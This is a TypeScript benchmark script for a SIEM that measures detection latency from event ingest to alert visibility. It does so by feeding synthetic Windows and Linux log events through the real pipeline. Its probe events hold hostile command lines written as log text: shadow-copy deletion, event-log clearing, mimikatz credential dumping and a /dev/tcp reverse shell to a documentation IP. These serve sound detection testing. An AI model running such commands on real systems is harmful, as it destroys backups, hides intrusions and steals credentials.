/**
 * Detection-latency benchmark: event arrival → alert visible.
 *
 * WHY THIS IS THE NUMBER THAT MATTERS. Throughput is a commodity — anyone can
 * add cores. Time-to-detect is the product: ransomware encrypts in minutes, so
 * the gap between "the event arrived" and "an analyst (or a playbook) can act on
 * it" is the whole value of a SIEM. This repo measured ingest throughput, parser
 * throughput, rule throughput and cross-tier query latency, but never the one
 * end-to-end number a SOC actually feels.
 *
 * WHAT IS MEASURED: wall-clock from handing an event to the REAL ingest path
 * (batchLogWriter.enqueue, exactly as syslog/HEC/agent/OTLP do) until a row for
 * that event is SELECT-able from the alerts table. That deliberately includes
 * every step an operator waits on:
 *
 *   enqueue → onPreWrite single-event correlation → rule match → alert INSERT
 *   → committed and visible to a reader
 *
 * It is measured, not modelled. No stage is stubbed, mocked or timed in
 * isolation, and the DB round-trip is inside the number rather than excluded to
 * flatter it.
 *
 * WHY THE ARCHITECTURE MAKES THIS SMALL: startRealtimePipeline registers TWO
 * hooks on the writer — `onPreWrite`, which evaluates single-event
 * (threshold === 1) rules SYNCHRONOUSLY before the event is even batched, and
 * `onFlush`, which runs the multi-event correlator after a lane flush (10 ms
 * critical … 100 ms low). Single-event detections therefore do not wait for a
 * batch window at all. Multi-event rules (threshold, sequence, aggregation) are
 * a different population and are NOT what this measures — see the caveats.
 *
 * SELF-CALIBRATING: rather than hard-coding a rule name that a future content
 * change could retire — leaving the benchmark silently measuring nothing — it
 * probes candidate event shapes through the real matcher (_prefilterMatchIds)
 * and only uses shapes that genuinely match a loaded rule. If none do, it says
 * so and exits non-zero instead of reporting a flattering empty result.
 *
 * WHAT IT DELIBERATELY NEUTRALISES, AND WHY THAT IS NOT CHEATING: the engine
 * refuses to fire the same rule twice inside its own time window — via the
 * `last_triggered < windowStart` gate on the rule row for ungrouped rules, and
 * via isGroupOnCooldown() for grouped ones. That is alert-storm control, and it
 * is orthogonal to how FAST a detection surfaces. Left in place it does not slow
 * the measurement down, it destroys the sample: the first probe of each rule is
 * detected and every subsequent one produces no alert at all, so a 30-sample run
 * collects 4 points. So before each probe this resets the cooldown for the
 * specific rules calibration proved these shapes fire (never a blanket reset) and
 * clears the in-memory group map. Nothing on the measured path is touched — the
 * clock starts AFTER the reset, and the enqueue → correlate → INSERT → visible
 * sequence is the unmodified production one.
 *
 * ⚠ IT THEREFORE WRITES TO correlation_rules.last_triggered. Run it against a
 * development database, not production: a reset rule may re-alert on live
 * traffic it would otherwise have suppressed.
 *
 * Requires DATABASE_URL with seeded correlation rules. Run:
 *   DATABASE_URL=postgres://…  npx tsx tools/bench-detect-latency.ts [samples] [bgEps]
 *
 * bgEps > 0 runs sustained background ingest CONCURRENTLY with the probes, which
 * is the only way to answer what happens once IMMEDIATE_EVAL_BUDGET is exhausted.
 * The headline finding from that mode is about COVERAGE, not speed: across every
 * rate measured (unloaded through ~3,300 EPS achieved) detection stayed 100/100.
 * Latency degrades under load — single-digit ms unloaded, tens to hundreds of ms
 * loaded — but nothing went undetected, which is the behaviour the design
 * intends (the immediate path is a latency nicety; the batch path is
 * authoritative and re-evaluates every rule). Loaded p50 varies 3-4x run to run
 * on a 4 vCPU box, so treat single loaded numbers as indicative only; the run
 * prints that warning itself.
 *
 * #StumpIndustriesLLC;)
 */

import { randomBytes, randomUUID } from "crypto";

if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = randomBytes(48).toString("hex");
if (!process.env.FIELD_ENCRYPTION_KEY) process.env.FIELD_ENCRYPTION_KEY = randomBytes(32).toString("hex");
process.env.EXSIEM_OFFLINE = process.env.EXSIEM_OFFLINE || "true";

const SAMPLES = parseInt(process.argv[2] ?? "150", 10);
/**
 * Sustained background ingest, in events/sec, run CONCURRENTLY with the probes.
 *
 * 0 (the default) reproduces the original unloaded run exactly. Any other value
 * turns this into the measurement the unloaded number cannot make: the header
 * says latency "rises to the lane flush interval" once IMMEDIATE_EVAL_BUDGET is
 * exhausted, and that sentence was reasoning about the code, not a measurement.
 * With a load rate set, the run answers it with data instead.
 */
const BG_EPS = parseInt(process.argv[3] ?? "0", 10);
// The correlator only runs immediate evaluation for rules whose tenant matches
// the event's EXACTLY (`(rule.tenantId||"") !== (tenantId||"")` → skip), so the
// probe must ride the tenant the rules are actually seeded under.
const TENANT = process.env.BENCH_TENANT ?? "default";
const POLL_MS = 1;
// Generous for a path whose expected value is single-digit milliseconds. A probe
// that has not produced an alert in this long has not been slow — it has been
// SUPPRESSED (see the re-fire cooldown note below), and waiting longer only
// makes the run slower without changing the answer.
const TIMEOUT_MS = 3_000;

const now = () => Number(process.hrtime.bigint()) / 1e6;
const pct = (s: number[], p: number) => (s.length ? s[Math.min(s.length - 1, Math.floor(s.length * p))] : 0);

/**
 * Candidate shapes; the harness keeps only those a loaded rule actually matches.
 *
 * `ext` is varied PER SAMPLE and every shape carries one, because alert dedup
 * fingerprints on `tenant:rule:<groupVal|sourceIp>:<window-bucket>` — repeating
 * an entity inside the rule's time window folds into an ON CONFLICT dedup hit
 * and creates NO new alert row. A benchmark that reused one source IP would time
 * out on every sample after the first and report a false "nothing detected".
 */
function candidateShapes(uniq: string, host: string, srcIp: string): any[] {
  // srcIp is per-sample and set on EVERY shape: for a non-grouped rule the dedup
  // discriminator is `log.sourceIp ?? ""`, so shapes that omit it all collapse to
  // one fingerprint and only the first probe per rule ever creates an alert row.
  return [
    // Ransomware precursor — one occurrence is the detection; no threshold.
    { source: "windows", level: "error", category: "process",
      message: `Process Create: CommandLine: vssadmin.exe delete shadows /all /quiet Image: C:\\Windows\\System32\\vssadmin.exe User: ${host}\\svc ${uniq}`,
      sourceIp: srcIp, user: `svc-${uniq}`, action: "process_create" },
    // Audit-log clearing — anti-forensics, single-event by nature.
    { source: "windows", level: "error", category: "security",
      message: `EventID 1102 The audit log was cleared. Subject: Account Name: admin-${uniq} Computer: ${host} ${uniq}`,
      sourceIp: srcIp, user: `admin-${uniq}`, action: "log_cleared" },
    { source: "windows", level: "error", category: "process",
      message: `Process Create: CommandLine: wevtutil.exe cl Security Image: C:\\Windows\\System32\\wevtutil.exe User: ${host}\\admin ${uniq}`,
      sourceIp: srcIp, user: `admin-${uniq}`, action: "process_create" },
    // Shadow-copy destruction via WMI — same class.
    { source: "windows", level: "error", category: "process",
      message: `Process Create: CommandLine: wmic.exe shadowcopy delete Image: C:\\Windows\\System32\\wbem\\wmic.exe User: ${host}\\svc ${uniq}`,
      sourceIp: srcIp, user: `svc-${uniq}`, action: "process_create" },
    // Credential dumping.
    { source: "windows", level: "error", category: "process",
      message: `Process Create: CommandLine: mimikatz.exe sekurlsa::logonpasswords Image: C:\\Temp\\mimikatz.exe User: ${host}\\svc ${uniq}`,
      sourceIp: srcIp, user: `svc-${uniq}`, action: "process_create" },
    // Linux: shadow-file read + reverse shell.
    { source: "linux_secure", level: "error", category: "process",
      message: `bash: /dev/tcp/198.51.100.9/4444 0>&1 reverse shell spawned by ${host} ${uniq}`,
      sourceIp: srcIp, user: `svc-${uniq}`, action: "process_create" },
  ];
}

/**
 * Background noise for the loaded run. Deliberately NOT the probe shapes: this
 * is meant to consume the immediate-evaluation budget and the write path the way
 * ordinary traffic does, not to generate alerts of its own. A noise corpus that
 * matched rules would measure alert-storm handling rather than the latency of a
 * detection buried in ordinary volume, which is the realistic case.
 */
function noiseEvent(i: number): any {
  const ip = `10.${(i >> 16) & 255}.${(i >> 8) & 255}.${i & 255}`;
  const shapes = [
    { source: "nginx", level: "info", category: "web",
      message: `${ip} - - [02/Aug/2026:12:00:00 +0000] "GET /healthz HTTP/1.1" 200 612 "-" "kube-probe/1.29"`,
      sourceIp: ip, port: 443, protocol: "tcp", action: "allowed" },
    { source: "named", level: "info", category: "dns",
      message: `client @0x7f ${ip}#54321 (telemetry.example.com): query: telemetry.example.com IN A + (10.0.0.53)`,
      sourceIp: ip },
    { source: "app", level: "info", category: "application",
      message: `heartbeat ok queue_depth=${i % 40} latency_ms=${i % 25}`, sourceIp: ip },
  ];
  return { ...shapes[i % shapes.length], id: randomUUID(), tenantId: TENANT, timestamp: new Date(), rawPayload: {} };
}

async function main(): Promise<void> {
  if (!process.env.DATABASE_URL) {
    console.log("⚠️  DATABASE_URL not set — skipping detection-latency benchmark.");
    return;
  }

  const os = await import("os");
  const { db } = await import("../server/db");
  const { sql } = await import("drizzle-orm");
  const { batchLogWriter } = await import("../server/batchLogWriter");
  const rp = await import("../server/realtimePipeline");

  console.log("\n═══════════════════════════════════════════════════════════════");
  console.log("  ExSIEM detection latency — event arrival → alert visible");
  console.log("═══════════════════════════════════════════════════════════════");
  console.log(`  host cores : ${os.cpus().length}   tenant: ${TENANT}   samples: ${SAMPLES}`);

  if (!(await rp.ensureRulesLoaded(60_000))) {
    console.log("  ❌ rules did not load — is the DB seeded?"); process.exit(1);
  }
  console.log(`  rules loaded : ${rp._fullScanRuleCount()}`);

  batchLogWriter.start();
  rp.startRealtimePipeline();
  await new Promise((r) => setTimeout(r, 1500));

  /**
   * Calibrate EMPIRICALLY, not from rule metadata.
   *
   * The first cut of this benchmark picked plausible-looking shapes (failed
   * password, sudo failure, firewall deny) and assumed they were single-event
   * detections. They are not — good content models those as THRESHOLD rules, so
   * 25 probes produced exactly ONE alert (fired after 6 contributing events, then
   * deduped) and every sample timed out. A latency benchmark that cannot tell a
   * single-event rule from a threshold rule is measuring the content's window,
   * not the engine.
   *
   * So: actually send one probe per shape and keep only the shapes that produce
   * an attributable alert on ONE event. If none do, refuse to report.
   */
  const proven: number[] = [];
  // The rules those shapes actually fired, learned from the alert rather than
  // guessed from rule metadata — this is the exact set whose cooldown the run is
  // entitled to reset, and keeping it tight is what stops this from becoming a
  // blanket "re-arm every rule in the tenant".
  const provenRuleIds = new Set<string>();
  const probeLogIds: string[] = [];
  const cal = candidateShapes("calib", "CALHOST", "203.0.113.250");
  for (let idx = 0; idx < cal.length; idx++) {
    const logId = randomUUID();
    probeLogIds.push(logId);
    batchLogWriter.enqueue({ ...cal[idx], id: logId, tenantId: TENANT, timestamp: new Date(), rawPayload: {} } as any);
    const deadline = now() + 4000;
    while (now() < deadline) {
      const r: any = await db.execute(sql`
        SELECT correlation_rule_id FROM alerts
         WHERE tenant_id = ${TENANT} AND ${logId} = ANY(source_log_ids) LIMIT 1`);
      const rows = r.rows ?? r;
      if (rows.length > 0) {
        proven.push(idx);
        const rid = rows[0].correlation_rule_id ?? rows[0].correlationRuleId;
        if (rid) provenRuleIds.add(String(rid));
        break;
      }
      await new Promise((res) => setTimeout(res, 5));
    }
  }
  if (proven.length === 0) {
    console.log("  ❌ no candidate shape produced an alert from a SINGLE event.");
    console.log("     Every match was threshold/multi-event content, so there is no");
    console.log("     single-event latency to measure. Refusing to report a number.");
    process.exit(1);
  }
  console.log(`  single-event shapes proven: ${proven.length}/${cal.length}   (rules: ${provenRuleIds.size})`);
  const ruleIdList = [...provenRuleIds];
  if (ruleIdList.length === 0) {
    console.log("  ⚠  no correlation_rule_id on the calibration alerts — cannot scope the");
    console.log("     cooldown reset, so it is skipped. Expect most samples to be suppressed.");
  }
  console.log("───────────────────────────────────────────────────────────────");

  // ── Background load ────────────────────────────────────────────────────────
  // Started AFTER calibration so the shape-proving step is never fighting it —
  // a shape that failed to prove under load would be recorded as "not a
  // single-event rule", which is a different and false conclusion.
  let bgSent = 0;
  let bgTimer: NodeJS.Timeout | undefined;
  const bgStart = now();
  if (BG_EPS > 0) {
    const perTick = Math.max(1, Math.round(BG_EPS / 100)); // 10 ms ticks
    bgTimer = setInterval(() => {
      for (let k = 0; k < perTick; k++) batchLogWriter.enqueue(noiseEvent(bgSent + k) as any);
      bgSent += perTick;
    }, 10);
    // Let the load reach steady state before the first probe, so sample 1 is not
    // measured against an empty pipeline and reported as if it were loaded.
    await new Promise((r) => setTimeout(r, 2000));
    console.log(`  background load : ${BG_EPS.toLocaleString()} EPS target, warmed 2s`);
  }

  const latencies: number[] = [];
  let timedOut = 0;

  for (let i = 0; i < SAMPLES; i++) {
    // Unique entity per sample so each probe mints its own dedup fingerprint.
    const shape = candidateShapes(`p${i}`, `HOST${i}`, `198.51.${Math.floor(i/256)%256}.${i%256}`)[proven[i % proven.length]];
    const logId = randomUUID();
    probeLogIds.push(logId);
    const entry: any = {
      ...shape, id: logId, tenantId: TENANT, timestamp: new Date(), rawPayload: {},
      message: `${shape.message} probe=${logId}`,
    };

    // Re-arm the rules this probe is about to trip, BEFORE the clock starts, so
    // neither the UPDATE nor the map clear is charged to the measured latency.
    // One parameterized statement per rule rather than a hand-built ARRAY[…]
    // literal: the ids come from the DB and are UUIDs, but assembling raw SQL by
    // string-quoting values is a habit worth not having in this repo, and the
    // list is a handful of rules on a path that is not being timed.
    for (const rid of ruleIdList) {
      await db.execute(
        sql`UPDATE correlation_rules SET last_triggered = NULL WHERE id = ${rid}`,
      ).catch(() => {});
    }
    rp._clearGroupCooldowns();

    const t0 = now();
    batchLogWriter.enqueue(entry);

    // Poll until an alert attributable to THIS event is readable. Attribution is
    // by source_log_ids, not by time window — a time window would happily credit
    // an unrelated alert fired by background activity and report a latency that
    // belongs to someone else's event.
    let seen = -1;
    while (now() - t0 < TIMEOUT_MS) {
      const r: any = await db.execute(sql`
        SELECT 1 FROM alerts
         WHERE tenant_id = ${TENANT} AND ${logId} = ANY(source_log_ids)
         LIMIT 1
      `);
      if ((r.rows ?? r).length > 0) { seen = now() - t0; break; }
      await new Promise((res) => setTimeout(res, POLL_MS));
    }
    if (seen < 0) timedOut++; else latencies.push(seen);
    // Space probes slightly so a burst does not trip IMMEDIATE_EVAL_BUDGET
    // (100 evals / 100 ms) and silently divert samples to the batch path.
    await new Promise((r) => setTimeout(r, 5));
  }

  if (bgTimer) clearInterval(bgTimer);
  // The ACHIEVED rate, not the requested one. A 4 vCPU box asked for 20k EPS
  // will not deliver 20k, and reporting the target as though it were the load
  // would attribute a latency to a rate that never happened.
  const bgAchieved = BG_EPS > 0 ? Math.round(bgSent / ((now() - bgStart) / 1000)) : 0;

  latencies.sort((a, b) => a - b);
  const mean = latencies.reduce((s, v) => s + v, 0) / Math.max(1, latencies.length);

  console.log(`  detected      : ${latencies.length}/${SAMPLES}${timedOut ? `   (${timedOut} suppressed — see below)` : ""}`);
  if (timedOut > 0) {
    console.log(`  ⓘ  Suppressed probes are NOT slow detections. They produced no alert at`);
    console.log(`     all, so they are excluded from the percentiles rather than counted as`);
    console.log(`     huge latencies. The engine fires a rule at most once per time window —`);
    console.log(`     the last_triggered gate on the rule row for ungrouped rules,`);
    console.log(`     isGroupOnCooldown() for grouped ones. This run re-arms the rules it`);
    console.log(`     calibrated against before each probe, so a residue here means a probe`);
    console.log(`     tripped some OTHER rule that is still cooling down, or lost the`);
    console.log(`     alert-level ON CONFLICT(fingerprint) dedup race.`);
  }
  if (latencies.length === 0) {
    console.log("  ❌ nothing was detected — no latency to report.");
    process.exit(1);
  }
  console.log("───────────────────────────────────────────────────────────────");
  if (BG_EPS > 0) {
    console.log(`  BACKGROUND LOAD : ${bgAchieved.toLocaleString()} EPS achieved  (${BG_EPS.toLocaleString()} requested, ${bgSent.toLocaleString()} events)`);
    if (bgAchieved < BG_EPS * 0.9) {
      console.log(`  ⚠  The box did not sustain the requested rate. Quote the ACHIEVED`);
      console.log(`     figure — the latency below belongs to ${bgAchieved.toLocaleString()} EPS, not ${BG_EPS.toLocaleString()}.`);
    }
    console.log("───────────────────────────────────────────────────────────────");
  }
  console.log(`  DETECTION LATENCY (enqueue → alert SELECT-able, incl. DB commit)`);
  console.log(`    min  ${latencies[0].toFixed(1)} ms     mean ${mean.toFixed(1)} ms`);
  console.log(`    p50  ${pct(latencies,0.50).toFixed(1)} ms     p95  ${pct(latencies,0.95).toFixed(1)} ms     p99 ${pct(latencies,0.99).toFixed(1)} ms`);
  console.log(`    max  ${latencies[latencies.length-1].toFixed(1)} ms`);
  console.log("───────────────────────────────────────────────────────────────");
  console.log("  Read before quoting:");
  if (BG_EPS > 0) {
    console.log(`   · LOADED — measured while ${bgAchieved.toLocaleString()} EPS of unrelated traffic was`);
    console.log("     ingesting concurrently. Probes are still issued serially, so this");
    console.log("     is the latency of ONE detection buried in that volume, not the");
    console.log("     latency of many simultaneous detections.");
    console.log("   · IMMEDIATE_EVAL_BUDGET (100 evals / 100 ms ≈ 1,000 EPS) is a GLOBAL");
    console.log("     counter checked before the per-tenant filter, so background noise");
    console.log("     consumes it regardless of which tenant sent it. Above that rate");
    console.log("     detection is expected to fall back to the batch path — which is");
    console.log("     exactly what these numbers are measuring rather than asserting.");
    console.log("   · ONE LOADED RUN IS NOT A RESULT. Measured on a 4 vCPU box, repeated");
    console.log("     runs at the SAME requested rate gave p50 74.5 / 23.5 ms (2k) and");
    console.log("     p50 20.4 / 88.1 ms (5k) — 3x and 4x spreads. That is WIDER than the");
    console.log("     gap between neighbouring load points, so the ordering of adjacent");
    console.log("     rates is not resolvable here: repeat a point before believing it,");
    console.log("     and do not read a trend out of a single sweep.");
    console.log("   · PESSIMISTIC BY CONSTRUCTION. The load generator, the probe loop and");
    console.log("     the whole pipeline share ONE Node process and ONE event loop here,");
    console.log("     because the harness calls batchLogWriter.enqueue() directly rather");
    console.log("     than shipping over the network. In a real deployment the traffic");
    console.log("     comes from other machines and does not compete with the correlator");
    console.log("     for the same core. So treat a loaded figure as a LOWER BOUND on");
    console.log("     performance — some of the degradation shown is this harness taxing");
    console.log("     the very loop it is timing, and none of it is a competitor number.");
  } else {
    console.log("   · UNLOADED latency — probes are issued serially, so this is the");
    console.log("     floor, not behaviour under sustained ingest. The immediate path");
    console.log(`     is also budgeted (IMMEDIATE_EVAL_BUDGET, ~1,000 EPS); past that,`);
    console.log("     evaluation defers to the batch path and latency rises to the");
    console.log("     lane flush interval (10 ms critical … 100 ms low). That sentence");
    console.log("     is reasoning about the code — re-run with a load rate to MEASURE");
    console.log("     it:  npx tsx tools/bench-detect-latency.ts 150 5000");
  }
  console.log("   · SINGLE-EVENT rules only. Threshold / sequence / aggregation rules");
  console.log("     are inherently bounded by their own time window and are NOT");
  console.log("     represented here.");
  console.log("   · Includes the alert's DB commit and a poll interval of");
  console.log(`     ${POLL_MS} ms, so the true figure is up to ${POLL_MS} ms lower.`);
  console.log("   · No competitor was benchmarked. Comparisons to scheduled-search");
  console.log("     products are architectural reasoning, not a measurement taken");
  console.log("     here — do not present them as one.\n");

  await batchLogWriter.flushAll().catch(() => {});
  // Delete by the log ids this run minted, not by a title LIKE: the alert title
  // comes from the RULE, so a title match would have deleted real alerts belonging
  // to the operator and missed every probe alert it was meant to clean up.
  for (const id of probeLogIds) {
    await db.execute(
      sql`DELETE FROM alerts WHERE tenant_id = ${TENANT} AND ${id} = ANY(source_log_ids)`,
    ).catch(() => {});
  }
}

main().then(() => process.exit(0)).catch((e) => { console.error(e); process.exit(1); });
